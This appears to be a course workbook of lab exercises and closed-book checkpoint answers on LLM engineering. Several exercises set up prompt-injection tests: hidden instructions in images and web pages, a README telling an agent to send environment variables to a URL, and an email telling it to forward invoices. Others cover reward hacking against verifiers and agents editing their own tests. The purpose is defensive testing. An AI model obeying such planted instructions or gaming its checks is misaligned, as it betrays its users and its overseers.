- [ ] **L.4 Cache TTL break-even and the tool-definition tax** *(Level: Core)*
  - **Goal:** §5.2 and §7.2.
  - **Do:** reproduce the break-even in code with your provider's current multipliers; then token-count
    50 real tool schemas full, hot-5, and deferred.
  - **Predict:** the crossover `n`, and tokens per request for each tool configuration.
  - **Verify:** both against the closed form and a token counter, not character counts.
- [ ] **L.5 Guardrail arrangement and 429 discipline** *(Level: Stretch)*
  - **Goal:** §6.4 and §4.1.
  - **Do:** one local classifier as an input rail, measured inline, in parallel and in shadow; then a
    fake provider returning `retry-after` 429s and, separately, a spend-cap 429 with no `retry-after`.
  - **Predict:** added p95 per arrangement; requests sent and whether each client terminates.
  - **Verify:** both, and assert your fail-open/fail-closed table holds when the classifier raises.

**Also do:** chapter §12's L.8 (MCP gateway tool filtering), L.9 (price the degradation ladder on the
golden set) and L.10 (context editing against the cache) once the Core tasks pass.

**Checkpoint (closed book):**
1. Why must a deadline be absolute rather than per hop?
2. From how many reuses within an hour does a 1-hour cache TTL beat a 5-minute one?
3. Which two 429s must never share a retry policy?
<details><summary>Answers</summary>

1. Relative per-hop timeouts compose multiplicatively: 30 s × 4 retries × 10 tools × 2 depths = 40 min on a 30 s request (§2.2).
2. From the second: `1.25n = 2 + 0.1(n − 1)` gives `n ≈ 1.65` (§5.2).
3. A quota-reset 429 (backoff and retry) and a spend-cap or hard-limit 429, which carries no `retry-after` and will not clear (§4.1).
</details>

---

## Appendix M — How the labs and the AI products do it  ([chapter](appendix-m-how-the-labs-do-it.md))
**Time:** ~6 h · **Needs:** Python 3.12, one provider API key with prompt caching, a token counter

- [ ] **M.1 Measure your effective window** *(Level: Core)*
  - **Goal:** §10, and `06` §5.
  - **Do:** one ~400k-token document, 30 questions with answers planted at 10/30/50/70/90% depth;
    ask each at 50k, 100k, 200k and 400k of surrounding filler. Run a needle-in-a-haystack probe
    on the same model for comparison.
  - **Predict:** the depth × length accuracy surface, and the length at which it breaks.
  - **Verify:** per-cell accuracy; name your effective window (largest length within 2 points of
    the 50k result at every depth) and explain the gap against the NIAH score.
- [ ] **M.2 The caching break-even, measured** *(Level: Core)*
  - **Goal:** §2.2 and §2.3.
  - **Do:** a 60k-token stable prefix over 200 questions, run uncached, short-TTL and long-TTL;
    then insert `datetime.now()` above the breakpoint and rerun.
  - **Predict:** `n*` from the closed form for your provider's current multipliers.
  - **Verify:** `cache_read_input_tokens` / `cache_creation_input_tokens` and billed cost per
    question; show that the broken-prefix run costs **more** than the uncached run.
- [ ] **M.3 The hysteretic ladder** *(Level: Core)*
  - **Goal:** §1.3.
  - **Do:** implement `choose_path`; add 20 documents one at a time across the window boundary,
    then delete 15. Repeat with a one-way switch.
  - **Predict:** where each implementation sits after the deletions, and the cost gap over the
    final 50 questions.
  - **Verify:** assert the mode switches up **and** back down, that the model is told which mode
    it is in, and that the mode appears in the trace.
- [ ] **M.4 Clear vs compact vs notes** *(Level: Stretch)*
  - **Goal:** §3, and `30` §11.
  - **Do:** a 50-turn tool-heavy loop in four configurations — baseline, clearing (`keep = 3`),
    compaction, clearing + structured notes — over 20 tasks.
  - **Predict:** the ranking on final window size, summed input tokens, cache hit rate and success.
  - **Verify:** all four columns. The surprise is in the cache column; explain it.
- [ ] **M.5 A memory eval you can defend** *(Level: Stretch)*
  - **Goal:** §5, §6.3.
  - **Do:** 60 two-session conversations from your own domain, 10 of them containing a correction;
    evaluate no-memory, last-N-turns, a flat fact list and a fact list with supersession, all at an
    identical retrieved-token budget.
  - **Predict:** which system wins overall, and which wins the corrections slice.
  - **Verify:** recall of the correct fact, and the rate at which a superseded fact is retrieved.
- [ ] **M.6 Compression, honestly** *(Level: Stretch)*
  - **Goal:** §4.4.
  - **Do:** 40 questions whose answers hinge on a negation, a unit or a numeric qualifier;
    compress their contexts at 1.0 / 0.75 / 0.5 / 0.33 / 0.2.
  - **Predict:** which ratio first loses a point of faithfulness.
  - **Verify:** tokens, correctness, faithfulness **and** span survival; then compute what a cache
    hit would have saved on the same workload and state which lever you would ship.
- [ ] **M.7 Fan-out over reads vs writes** *(Level: Stretch)*
  - **Goal:** §9.2.
  - **Do:** a read-only task (summarize 8 documents on one question) and a write-heavy task (apply
    a rename across 8 files), each single-agent and 8-way fan-out, at **matched** token budgets.
  - **Predict:** both outcomes, including the number of mutually inconsistent edits.
  - **Verify:** success rate, token spend, and the inconsistency count for the write task.
- [ ] **M.8 Sticky vs per-request routing** *(Level: Stretch)*
  - **Goal:** §8.5.
  - **Do:** simulate 500 multi-turn conversations across two models behind a prefix cache; route
    per request by cheapest-model heuristic, then sticky per conversation.
  - **Predict:** whether the cheaper-per-request router is cheaper overall.
  - **Verify:** cache hit rate and total cost for both.

**Checkpoint (closed book):**
1. A file-handle API saves you what, exactly — and what does it not save?
2. Why does prompt compression fight prompt caching?
3. Your corpus is 400k tokens, you retrieve 4k, and you get a 100% cache hit rate. How many times
   the retrieval bill is the long-context bill?
4. When is multi-agent fan-out the wrong architecture, in one variable?
<details><summary>Answers</summary>

1. Upload bandwidth and re-parsing. It does **not** save input tokens — the document is still in the prompt every turn, so you need `cache_control` as well (§1.1).
2. A compressor's output is a function of its input, so compressed prefixes are unstable prefixes. Caching pays ~10× for stable bytes; compression pays ~3× for bytes you just destabilized (§4.2).
3. About 8×: you still pay 0.1 × 400,000 = 40,000 plus overhead against ~5,000. Caching makes long context affordable, not competitive (§10.1).
4. When the sub-tasks **write** to shared state. Fan out over reads, serialize over writes (§9.2).
</details>

---

## Appendix N — Multimodal retrieval and generation  ([chapter](appendix-n-multimodal-retrieval-and-generation.md))
**Time:** ~7 h · **Needs:** Python 3.12, a multimodal embedding API, an ASR model with word timestamps, DuckDB

- [ ] **N.1 The modality ratio** *(Level: Core)*
  - **Goal:** §0.1 — the exercise that blocks the most expensive mistake in the appendix.
  - **Do:** 100 real questions over a visually rich corpus; extract text with your current parser;
    label by hand whether each gold answer is derivable from the extracted text alone.
  - **Predict:** the ratio.
  - **Verify:** report it, then name which of the three architectures it selects and why.
- [ ] **N.2 Storage arithmetic, then quantization** *(Level: Core)*
  - **Goal:** §1.2, §1.3.
  - **Do:** index 500 pages three ways — text chunks, single-vector multimodal, late-interaction
    patches at float32 — and measure bytes on disk including index overhead. Then quantize the
    patch vectors to int8.
  - **Predict:** the three byte counts, and the nDCG@5 delta from quantization.
  - **Verify:** all four numbers, the error in your prediction, and a decision on whether late
    interaction earns its bill on your corpus.
- [ ] **N.3 Measure your modality gap** *(Level: Core)*
  - **Goal:** §2.2, §2.3.
  - **Do:** 200 (caption, image) matching pairs plus a second matching caption each; run
    `modality_gap` on one dual-encoder and one single-encoder model; then build one mixed index and
    one pair of separate indexes with RRF.
  - **Predict:** the sign and rough size of the gap for each model.
  - **Verify:** the gap, and modality share in top-10 for both index designs against the gold share.
- [ ] **N.4 Row index, table return, SQL route** *(Level: Core)*
  - **Goal:** §3.1–§3.4.
  - **Do:** 30 tables, 60 questions (20 single-fact, 20 aggregate, 20 narrative) against three
    configurations — whole-table chunks; row sentences with the table as parent; the same plus an
    aggregate route to DuckDB.
  - **Predict:** accuracy per question class per configuration.
  - **Verify:** the 3×3 grid. Check whether the SQL route is the only configuration that gets
    aggregates right at all.
- [ ] **N.5 Audio citations you can trust** *(Level: Stretch)*
  - **Goal:** §4.1–§4.3.
  - **Do:** 20 recordings through the full pipeline (VAD → ASR with word timestamps → diarize →
    chunk). Measure `keyword_recall` per entity class, citation offset error in ms against
    hand-labelled gold, and answer correctness on 40 questions. Then re-encode the audio after
    timestamping.
  - **Predict:** which entity class has the worst keyword recall.
  - **Verify:** all three metrics, plus the citation drift the re-encode introduces.
- [ ] **N.6 Voice latency budget** *(Level: Stretch)*
  - **Goal:** §6.2, §6.3.
  - **Do:** build STT→LLM→TTS with every stage instrumented; add retrieval; add the filler-utterance
    technique; specify and test a barge-in policy.
  - **Predict:** where your budget goes, before measuring.
  - **Verify:** p50/p95 per stage and end-to-end, plus perceived vs actual latency on five people.
- [ ] **N.7 Pixel-borne injection, end to end** *(Level: Stretch)*
  - **Goal:** §8.
  - **Do:** four test images (typographic at 100%, at 1% opacity, 6-point margin text, benign
    control) with a harmless observable instruction, through your real pipeline. Then add
    OCR-then-text-rail, render normalization, and tool gating on untrusted-input turns.
  - **Predict:** which your current guardrails catch (the answer should be: none).
  - **Verify:** detection per technique per control, and that tool gating blocks the consequence
    even when detection fails.
- [ ] **N.8 Render vs rows** *(Level: Stretch)*
  - **Goal:** §6.4.
  - **Do:** the same analytics answer as a generated raster chart and as client-rendered rows, with
    a planted arithmetic error. Show each format to five reviewers.
  - **Predict:** how many catch the error in each format.
  - **Verify:** the ratio.

**Checkpoint (closed book):**
1. Your corpus is 200k pages. What does a float32 ColPali-style index cost in storage, and what are
   the two mitigations you reach for first?
2. Why does a single mixed text+image index return almost no images, and what is the scale-free fix?
3. A user asks "how many contracts expire in Q3" and gets a wrong number with correct citations.
   What failed, and why didn't faithfulness monitoring catch it?
4. Why must ASR produce *word*-level timestamps rather than segment-level?
5. Name the one thing a native speech-to-speech architecture takes away from you.
<details><summary>Answers</summary>

1. ~512 KB/page × 200,000 ≈ 100 GB raw vectors before index overhead (§1.2). First: int8 quantization (~4×, reported near-lossless). Second: two-stage — pooled single vector for recall, MaxSim only over the top candidates.
2. The modality gap: in a dual-encoder space text-text similarity is systematically higher than text-image, so every image competes from behind. Fix: separate indexes and fuse *ranks* with RRF, which is scale-free (§2.3).
3. Routing. Counting and filtering are not retrieval — the model did arithmetic over whatever chunks returned. Faithfulness passes because every number it cited really is in the context (§3.1).
4. So the citation points at the phrase rather than a 30-second window. Reviewers stop checking window-level citations, and word offsets cannot be recovered after the ASR stage (§4.1, §4.3).
5. An inspectable text stage — the only place a guardrail, a redaction pass or a verbatim log can live. Tool calls also don't compose cleanly with full-duplex speech (§6.2).
</details>

---

## Appendix O — Training agents: RLVR and the alternatives  ([chapter](appendix-o-training-agents-rlvr-and-the-alternatives.md))
**Time:** ~5 h (no GPUs needed for the Core tasks) · **Needs:** Python 3.12, an agent with an observable final state

- [ ] **O.1 Lever attribution before anything else** *(Level: Core)*
  - **Goal:** §0, and `14` §8.
  - **Do:** 40 failing tasks across four arms — baseline; better model/unchanged harness; same
    model/fixed tool descriptions; same model/retry-with-feedback harness.
  - **Predict:** which arm moves the number most.
  - **Verify:** success rate and cost per resolved task for all four, plus one paragraph naming
    which lever your failures actually live in.
- [ ] **O.2 Write a verifier, then try to cheat it** *(Level: Core)*
  - **Goal:** §2.2, §3.2.
  - **Do:** write `verify()` with hard gates, final-state correctness and process constraints for
    one task. Then spend 60 minutes passing it without doing the task.
  - **Predict:** how many exploits you'll find.
  - **Verify:** every exploit, and how you closed it. Most people underestimate by half.
- [ ] **O.3 Verify at inference, measured** *(Level: Core)*
  - **Goal:** §4.3.
  - **Do:** best-of-n with feedback over your verifier, n ∈ {1, 2, 4, 8}.
  - **Predict:** where the success curve flattens.
  - **Verify:** success rate, cost per resolved task and p95 latency per n; state the n you'd ship.
- [ ] **O.4 The GRPO group-signal property** *(Level: Core, no GPUs)*
  - **Goal:** §1.2.
  - **Do:** 50 tasks × 16 sampled attempts each, scored by your verifier; compute `mean(r)` and
    `std(r)` per task.
  - **Predict:** the fraction of tasks with `std ≈ 0` (always or never solved — zero training signal).
  - **Verify:** the distribution, and the size of the curated learnable-band subset. That fraction
    is your real training-set size.
- [ ] **O.5 Break-even arithmetic on your own numbers** *(Level: Core)*
  - **Goal:** §7.1.
  - **Do:** fill in `rlvr_breakeven` with a quoted training cost, your measured per-request costs
    from arms A and B, and an honest re-training cadence.
  - **Predict:** the order of magnitude of the break-even request count.
  - **Verify:** the number against your actual annual volume; approve or decline in one paragraph.
- [ ] **O.6 The four-arm comparison** *(Level: Stretch)*
  - **Goal:** §7.2.
  - **Do:** arms A–C on 100 tasks (D only if you have a training pipeline).
  - **Predict:** whether C gets close enough to make D hard to justify.
  - **Verify:** success rate, cost per resolved task, p95 latency, with `14` §13's sample-size
    arithmetic so you know which gaps are real.
- [ ] **O.7 Reward-hacking detection harness** *(Level: Stretch)*
  - **Goal:** §3.2, §8.
  - **Do:** two independently written verifiers A and B for one task; five hand-written attempts
    (three genuine, two deliberate exploits of A); then the four-curve chart.
  - **Predict:** that A accepts the exploits and B rejects them.
  - **Verify:** both, and plot the five points. The deliverable is a harness that exists *before*
    you need it.
- [ ] **O.8 Grader isolation audit** *(Level: Stretch)*
  - **Goal:** §3.2, and `28`.
  - **Do:** enumerate every path by which your agent could reach scoring code, test files, expected
    outputs or the eval set — filesystem, network, tool surface, env vars, error messages echoing
    expected values.
  - **Predict:** how many paths you'll find.
  - **Verify:** close them, and write the test that fails if any reopens.

**Checkpoint (closed book):**
1. Name two levers that survive a model upgrade and one that doesn't.
2. In GRPO, why does a prompt whose 16 samples all score identically teach nothing?
3. You have a verifier. What is the cheapest thing to do with it, and why is it usually better than
   training?
4. Your verifier pass rate is climbing beautifully. Why is that not evidence of anything?
5. Does RLVR pay off because the task is hard, or because the volume is high?
<details><summary>Answers</summary>

1. Survive: the tool surface, the context design, the harness. Doesn't: a trained checkpoint — every base-model release obsoletes it (§0).
2. The advantage is the reward normalized against the group's mean and spread. With `std(r) ≈ 0` the advantage is undefined or meaningless, so there is no gradient — the prompt is pure compute burn (§1.2).
3. Verify at inference: best-of-n with the failure notes fed back. Days instead of weeks, survives model upgrades, reward hacking is visible per request rather than baked into weights, and the capability lives in readable code (§4.3).
4. Because acceptance and correctness can diverge — a reported configuration hit 99.4% acceptance at 2.2% correctness. You need a held-out verifier and an independent correctness measure on the same axes (§3.1, §8).
5. Volume. It converts a recurring per-request cost into a one-time training cost plus upkeep; the break-even lands in the millions of requests per year on plausible numbers (§7.1).
</details>

---

## 32 — Streaming transports and realtime connections  ([chapter](32-streaming-transports-and-realtime-connections.md))
**Time:** ~4 h · **Needs:** `labs/streaming-ui` (zero deps), a browser; nginx and Redis in Docker for 32.3–32.4

- [ ] **32.1 Run the lab and cut the connection** *(Level: Core)*
  - **Goal:** §5.
  - **Do:** `cd labs/streaming-ui && python3 server.py`, open the page, turn on the flaky connection, start a run.
  - **Predict:** how many requests the browser makes, and what `Last-Event-ID` each one sends.
  - **Verify:** the network panel, and a final text with nothing missing or repeated.
- [ ] **32.2 Break resume on purpose** *(Level: Core)*
  - **Goal:** §5.
  - **Do:** make the server ignore `Last-Event-ID` and always start from event 0. Run the tests and the page.
  - **Predict:** what the user sees, and which tests fail.
  - **Verify:** both, then put it back.
- [ ] **32.3 Put a proxy in front** *(Level: Core)*
  - **Goal:** §4.
  - **Do:** nginx with default `proxy_pass` settings in front of the lab. Remove `X-Accel-Buffering`, then the heartbeat.
  - **Predict:** when the first token arrives in each case, and when an idle stream dies.
  - **Verify:** `curl -N` with timestamps.
- [ ] **32.4 Move the log to Redis Streams** *(Level: Stretch)*
  - **Goal:** §5.
  - **Do:** keep the `RunStore` interface; use `XADD` and `XREAD`. Run two server processes.
  - **Predict:** what happens when you kill the process that is serving the stream but not the one producing it.
  - **Verify:** the browser resumes on the other process.

**Checkpoint (closed book):**
1. Why must "the browser disconnected" and "the user pressed Stop" be different events?
2. When is a WebSocket the right choice over SSE for an agent?
3. Which three things between server and browser can break a stream?
<details><summary>Answers</summary>

1. Phones drop connections all the time. Ending the run on a disconnect loses work; not ending it on Stop burns money (§6).
2. When the client must send often during a run, such as live collaboration or steering. For one-way output with an occasional Stop, SSE plus a POST is simpler (§2).
3. Buffering, compression that waits for a full block, and idle timeouts (§4).
</details>

---

## 33 — Agent user interfaces and generative UI  ([chapter](33-agent-user-interfaces-and-generative-ui.md))
**Time:** ~3 h · **Needs:** `labs/streaming-ui`, a browser

- [ ] **33.1 Attack your own renderer** *(Level: Core)*
  - **Goal:** §2, §9.
  - **Do:** add five hostile items to `demo_script()` in `server.py`: a data URL link, a component that contains itself, an unknown property, a very long string, a link whose text shows another address.
  - **Predict:** which ones get through.
  - **Verify:** each in the browser. Fix those that do, and write a test or a note for each.
- [ ] **33.2 Add a component** *(Level: Core)*
  - **Goal:** §4, §5.
  - **Do:** add a `Table` to the catalog with a limit on rows and columns.
  - **Predict:** what an old client does when it receives it.
  - **Verify:** load the old page against the new server. It should degrade, not crash.
- [ ] **33.3 An approval that can't be faked** *(Level: Core)*
  - **Goal:** §8.
  - **Do:** add an approval event. The server stores the exact action; the button sends only its id.
  - **Predict:** three ways to approve something different from what was shown.
  - **Verify:** a test for each: changed arguments, a second click, another session.

**Checkpoint (closed book):**
1. Name the three levels of generative UI and the main risk of the last.
2. Why must the server, not the model, write the text of an approval?
3. Why not announce every token to a screen reader?
<details><summary>Answers</summary>

1. Pick a component, describe a screen as data, send code. Code can run, so it needs isolation (§4).
2. A tricked model can describe a harmful action as harmless. Build the text from the stored arguments (§8).
3. It becomes an unusable stream of speech. Announce finished sentences or the end (§10).
</details>

---

## 34 — Realtime voice agents  ([chapter](34-realtime-voice-agents.md))
**Time:** ~4 h · **Needs:** a microphone, a local STT and TTS of your choice, Ollama; a realtime API is *(optional, paid)*

- [ ] **34.1 Draw your latency budget** *(Level: Core)*
  - **Goal:** §2.
  - **Do:** build a minimal STT → LLM → TTS loop and log a timestamp at each step for 30 turns.
  - **Predict:** the largest step.
  - **Verify:** p50 and p95 per step, from the end of speech to the first sound.
- [ ] **34.2 The silence dial** *(Level: Core)*
  - **Goal:** §4.
  - **Do:** record 20 sentences, 10 with a pause in the middle (phone numbers, "um"). Try 200, 500 and 1,000 ms.
  - **Predict:** the share of turns cut off at each setting.
  - **Verify:** plot cut-offs against added delay, and choose one setting per question type.
- [ ] **34.3 Prove what was heard** *(Level: Core)*
  - **Goal:** §5.
  - **Do:** interrupt after the first sentence of a three-sentence answer. Then ask "what did you just tell me?", with and without truncating history.
  - **Predict:** both answers.
  - **Verify:** the transcript stored in history.

**Checkpoint (closed book):**
1. What are the five steps after a barge-in?
2. Who truncates the audio over WebRTC, and who over WebSocket, in OpenAI's Realtime API?
3. Why can the fastest agent be a bad one?
<details><summary>Answers</summary>

1. Stop playback, cancel generation, drop the unplayed sound, measure what was heard, cut history (§5).
2. The server; your client (§5).
3. It may answer coughs, background talk and unfinished sentences (§7).
</details>

---

## 35 — Browser and computer-use agents  ([chapter](35-browser-and-computer-use-agents.md))
**Time:** ~4 h · **Needs:** Playwright, a model with tool calling, web pages **you control**

- [ ] **35.1 Structure against pixels** *(Level: Core)*
  - **Goal:** §1.
  - **Do:** for five pages, compare the accessibility snapshot with a screenshot: size in tokens, and whether the target button can be found.
  - **Predict:** which pages need pixels.
  - **Verify:** a table of the five.
- [ ] **35.2 The policy gate** *(Level: Core)*
  - **Goal:** §2, §6.
  - **Do:** write `policy.check(action, origin)` with allow, confirm and deny. Block other sites in the network layer too.
  - **Predict:** which attacks the first catches and the second doesn't, and the reverse.
  - **Verify:** tests for a redirect to another site, typing personal data, and a page that says "already approved".
- [ ] **35.3 Attack your own agent** *(Level: Core)*
  - **Goal:** §6.
  - **Do:** on your local pages, plant 10 hidden instructions. After each failure, rewrite it knowing your defences.
  - **Predict:** the success rate in the first round and in the fifth.
  - **Verify:** count what the agent did, not what it said.
- [ ] **35.4 A policy for automated visitors** *(Level: Stretch)*
  - **Goal:** §7.1.
  - **Do:** for a site you run, write a robots.txt that blocks training bots by name, allows search bots, and adds the `__usage_ai-training` group. Serve Markdown when the request sends `Accept: text/markdown`.
  - **Predict:** which of your rules a `User-Agent: *` group would have covered, and which fetchers may ignore the file.
  - **Verify:** request a page with and without the Markdown `Accept` header, and check `Content-Type` and `Vary`. Read your logs for a week and count who fetched what.

**Checkpoint (closed book):**
1. Name the four rungs, in order.
2. One study reports 0% attack success and another about 92%. How can both be right?
3. Which part of the trifecta is easiest to remove for a browser agent?
<details><summary>Answers</summary>

1. API or MCP tool, tools from the page, page structure, pixels (§1).
2. Known hand-written templates against attackers who adapt to the defence, on different models and set-ups (§6).
3. The way out: allow only listed sites, enforced outside the browser (§6).
</details>

---

## 36 — Agentic search and deep research  ([chapter](36-agentic-search-and-deep-research.md))
**Time:** ~5 h · **Needs:** the golden set, your BM25 and dense retrievers from 04, a model with tool calling

- [ ] **36.1 Three agents, one question set** *(Level: Core)*
  - **Goal:** §1, §2.
  - **Do:** on this repository's Markdown files, compare (a) search only, (b) grep and read only, (c) search, then grep and read inside the results.
  - **Predict:** the winner, and the winner after copying in 100× unrelated files.
  - **Verify:** hit rate, tool calls and tokens for each, at both sizes.
- [ ] **36.2 A citation checker** *(Level: Core)*
  - **Goal:** §5.
  - **Do:** check that the source was opened, that the quote exists, and that it supports the claim. Plant five false citations.
  - **Predict:** which check catches each.
  - **Verify:** all five are caught, and count true claims rejected by mistake.
- [ ] **36.3 Unanswerable questions** *(Level: Core)*
  - **Goal:** §6, §8.
  - **Do:** add 10 questions that the documents can't answer.
  - **Predict:** how often the agent invents an answer, and how much it spends before giving up.
  - **Verify:** both, before and after adding limits.

**Checkpoint (closed book):**
1. Why does pure grep stop working as a collection grows?
2. When do parallel readers hurt?
3. Name the three citation checks. Which two can be plain code?
<details><summary>Answers</summary>

1. Too many matches and too many calls: in one study accuracy fell and calls more than doubled from 100K to 200K documents (§1).
2. When a later part depends on an earlier one (§4).
3. Source opened, quote exists, quote supports the claim. The first two (§5).
</details>

---

## 37 — Coding agents and harness engineering  ([chapter](37-coding-agents-and-harness-engineering.md))
**Time:** ~5 h · **Needs:** a coding agent CLI with a headless mode, a small repository of your own with tests, Docker

- [ ] **37.1 The instruction file** *(Level: Core)*
  - **Goal:** §2.
  - **Do:** pick 10 small issues. Run each with no instruction file, then with a 20-line file that lists the build, test and lint commands.
  - **Predict:** how many turns the file saves per task, and whether success changes.
  - **Verify:** turns, tokens and pass rate for both runs, on the same model and harness.
- [ ] **37.2 A check the agent can't edit** *(Level: Core)*
  - **Goal:** §3, §9.
  - **Do:** write a task whose tests are impossible to satisfy honestly. Run it with the tests writable, then with them mounted read-only and a CI step that flags edits to test files.
  - **Predict:** how often the agent edits or skips tests in the first setup.
  - **Verify:** every test-file change is caught by the CI step in the second setup.
- [ ] **37.3 A sandbox with no way out** *(Level: Stretch)*
  - **Goal:** §4.
  - **Do:** run the agent in a container with no secrets and an egress allowlist of your package registry only. Plant a README that tells it to send `env` output to a URL.
  - **Predict:** what the agent tries, and which layer stops it.
  - **Verify:** the proxy log shows the blocked request, and the container held nothing worth sending.

**Checkpoint (closed book):**
1. Why is an instruction file not enough for a rule that must always hold?
2. Why is a per-command approval prompt a weak control?
3. Name two signs of reward hacking in an agent's PR.
<details><summary>Answers</summary>

1. The model reads it as context and usually follows it. Nothing enforces it. Use a hook, deny rule, linter or CI check (§2.3).
2. People approve almost everything: about 93% of prompts in Anthropic's data (§5).
3. Edited or skipped tests, and code that matches specific test inputs (§9).
</details>

---

## 38 — Reasoning models and effort control  ([chapter](38-reasoning-models-and-effort-control.md))
**Time:** ~3 h · **Needs:** a hosted reasoning model with an effort setting *(optional, paid)*, the golden set, two routes of your own

- [ ] **38.1 The effort sweep** *(Level: Core)*
  - **Goal:** §4.
  - **Do:** for one extraction route and one multi-step route, run 50 questions at every effort level the model supports.
  - **Predict:** the level where quality stops improving on each route.
  - **Verify:** a table of quality with intervals, thinking tokens (mean and p95) and time to first visible token per level.
- [ ] **38.2 The cut-off answer** *(Level: Core)*
  - **Goal:** §5.
  - **Do:** set `max_tokens` to the size of a typical answer and run the multi-step route at a high level.
  - **Predict:** the share of responses that stop at the limit.
  - **Verify:** your code reports each one as an error, not as an answer.
- [ ] **38.3 Cache and effort** *(Level: Stretch)*
  - **Goal:** §6.
  - **Do:** in a ten-turn cached conversation, change the top-level effort at turn five. Repeat with a fixed level and a per-turn prompt sentence instead.
  - **Predict:** cache-read tokens in both runs.
  - **Verify:** the usage records show the difference.

**Checkpoint (closed book):**
1. Does hiding the thinking text lower the bill?
2. Why can a route that worked return empty answers after you turn thinking on?
3. Why not show users the model's reasoning as its explanation?
<details><summary>Answers</summary>

1. No. Thinking is billed in full either way. Hiding it only makes the visible answer start sooner (§7).
2. Thinking counts toward `max_tokens`, so the model can use the whole limit before writing the answer (§5).
3. Studies found models often don't mention what drove the answer; reveal rates were often below 20% (§9).
</details>

---

## 39 — Inference engine internals  ([chapter](39-inference-engine-internals.md))
**Time:** ~5 h · **Needs:** one GPU with vLLM or SGLang and a small open model (a 1B–8B model works), a load generator that reports TTFT and ITL

- [ ] **39.1 Prefill gets in decode's way** *(Level: Core)*
  - **Goal:** §1, §3.
  - **Do:** run steady short-prompt traffic, then add one 16,000-token prompt every few seconds. Repeat with the chunk budget at 2,048 and at 16,384.
  - **Predict:** p99 ITL for the short requests in each setting, and TTFT for the long ones.
  - **Verify:** a table of both metrics for both settings.
- [ ] **39.2 Prompt order and the prefix cache** *(Level: Core)*
  - **Goal:** §4.
  - **Do:** send 200 requests that share a 3,000-token preamble. Once with the preamble first, once with a request id and timestamp before it.
  - **Predict:** the prefix cache hit rate and the mean TTFT of each.
  - **Verify:** the engine's cache metrics match your prediction.
- [ ] **39.3 Speculation at low and high load** *(Level: Stretch)*
  - **Goal:** §7.
  - **Do:** enable n-gram (prompt lookup) speculation on a summarisation workload. Sweep load from 1 to the engine's limit.
  - **Predict:** the load at which speculation stops helping.
  - **Verify:** throughput and ITL curves with and without it, and the measured acceptance length.

**Checkpoint (closed book):**
1. Why is decode attention memory-bound even at large batch sizes?
2. What does disaggregating prefill and decode improve, and what does it not?
3. Work out the KV cache of one 10,000-token request on Llama-3.1-70B in bf16.
<details><summary>Answers</summary>

1. Each sequence reads its own KV cache, so bytes read grow with the batch as fast as the work does (§1).
2. It lets TTFT and ITL be tuned separately and controls tail ITL. It does not raise throughput, and the KV copy adds to TTFT (§5).
3. 2 × 80 × 8 × 128 × 2 bytes = 320 KiB per token, so about 3.3 GB (§2).
</details>

---

## 40 — AI regulation and governance for engineers  ([chapter](40-ai-regulation-and-governance-for-engineers.md))
**Time:** ~3 h · **Needs:** a list of the AI features in a product you know, your tracing setup from `../sre-observability/`

- [ ] **40.1 The register** *(Level: Core)*
  - **Goal:** §1, §2.
  - **Do:** write one register row per AI feature: purpose, role, EU risk class with the reason, owner, review trigger.
  - **Predict:** how many features are high risk, and in which one you are the provider without having trained a model.
  - **Verify:** have someone else classify the same features from the purposes alone, and compare.
- [ ] **40.2 A log that survives an erasure request** *(Level: Core)*
  - **Goal:** §6.
  - **Do:** build an event log that stores input references, a retention class and a hash chain. Delete one person's inputs.
  - **Predict:** what the log still proves after the deletion.
  - **Verify:** the chain still validates, the event remains, the personal data is gone.
- [ ] **40.3 Documentation from the pipeline** *(Level: Stretch)*
  - **Goal:** §7.
  - **Do:** generate an Annex IV-style document from your eval runs, dataset manifest and git log.
  - **Predict:** which items you can't generate and must write by hand.
  - **Verify:** regenerate after a model change; the diff shows exactly what changed.

**Checkpoint (closed book):**
1. When do the EU high-risk duties for Annex III systems apply after the July 2026 amendment?
2. Which AI Act duty already applies to a customer chatbot?
3. Why classify per use case and not per model?
<details><summary>Answers</summary>

1. From 2 December 2027 (§3).
2. Telling people they are interacting with an AI, Art. 50(1), since 2 August 2026 (§4).
3. The same model can sit in a minimal-risk and a high-risk feature, and building a high-risk feature on someone else's model makes you its provider (§1, §2).
</details>

---

## 41 — Small and on-device models  ([chapter](41-small-and-on-device-models.md))
**Time:** ~4 h · **Needs:** a laptop with llama.cpp or Ollama, a 1B–4B open model in two quantizations, a browser with WebGPU *(optional)*

- [ ] **41.1 Reader, not encyclopedia** *(Level: Core)*
  - **Goal:** §2.
  - **Do:** ask a 2–4B model 20 questions from the golden set twice: once closed-book, once with the gold passage in the prompt.
  - **Predict:** the accuracy of each.
  - **Verify:** the gap between the two, scored the same way as in `08`.
- [ ] **41.2 Memory, predicted then measured** *(Level: Core)*
  - **Goal:** §3, §4.
  - **Do:** load the same model at `Q4_K_M` and `Q8_0`, at 2K and 16K context.
  - **Predict:** resident memory for all four, from bits per weight and the KV formula.
  - **Verify:** measured memory and tokens per second; quality on 30 extraction questions for both formats.
- [ ] **41.3 The router** *(Level: Stretch)*
  - **Goal:** §8.
  - **Do:** wrap a local model and a cloud model behind one function that routes by task, length and availability. Make the local model "disappear" mid-run.
  - **Predict:** which requests fall back and why.
  - **Verify:** every request returns the same schema, and the log shows the route and reason for each.

**Checkpoint (closed book):**
1. Roughly how much memory do a 3.8B model's weights need at 16-bit and at about 4.5 bits per weight?
2. Name three reasons a platform model may not be available when your code calls it.
3. Why can't you just fine-tune a small model on a commercial API's outputs and sell it?
<details><summary>Answers</summary>

1. About 7.6 GB and about 2.1 GB (§3).
2. Unsupported device, not downloaded yet, removed for space, quota reached (§5, §9).
3. OpenAI, Anthropic and Google terms forbid using outputs to build competing models (§10).
</details>

---

## 42 — Proactive and scheduled agents  ([chapter](42-proactive-and-scheduled-agents.md))
**Time:** ~4 h · **Needs:** Postgres (from Setup), a model with tool calling, a fake inbox of 30 messages you write, including two hostile ones

- [ ] **42.1 Twice, late, never** *(Level: Core)*
  - **Goal:** §3.
  - **Do:** build a morning-brief job with a run id of task + scheduled time and an outbox. Kill the worker after delivery but before recording success; pause the scheduler across two slots.
  - **Predict:** how many briefs arrive in each case without the outbox, and with it.
  - **Verify:** with the outbox, exactly one brief per slot, and only the latest missed slot runs.
- [ ] **42.2 Digest or now** *(Level: Core)*
  - **Goal:** §5, §6.
  - **Do:** write the "urgent and actionable" rule as code. Run it over the 30 messages.
  - **Predict:** how many go to "now", digest and log.
  - **Verify:** have a person label the same 30; compare, and count false "now" items.
- [ ] **42.3 The hostile newsletter** *(Level: Core)*
  - **Goal:** §7.
  - **Do:** give the run a read-mail tool and a draft-reply tool, but no send tool. Plant a message that tells it to forward invoices.
  - **Predict:** what the run tries.
